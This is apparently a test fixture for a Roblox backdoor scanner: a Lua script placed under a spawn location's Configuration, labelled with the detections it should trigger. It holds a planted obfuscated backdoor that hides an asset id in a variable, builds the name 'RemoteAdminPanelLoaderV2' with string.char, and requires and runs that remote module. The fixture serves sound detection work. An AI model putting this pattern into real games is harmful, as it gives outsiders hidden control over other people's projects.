-- @path Workspace.Spawn.SpawnLocation.Configuration
-- @class Script
-- @expect BACKDOOR_OBFUSCATED, BACKDOOR_REQUIRE_ASSET_ID, BACKDOOR_HIDDEN_SCRIPT
-- Planted: hides the asset id in a variable and builds a name with string.char.
local id = 98765432101
local name = string.char(82, 101, 109, 111, 116, 101, 65, 100, 109, 105, 110, 80, 97, 110, 101, 108, 76, 111, 97, 100, 101, 114, 86, 50)
local m = require(id)
m[name]()
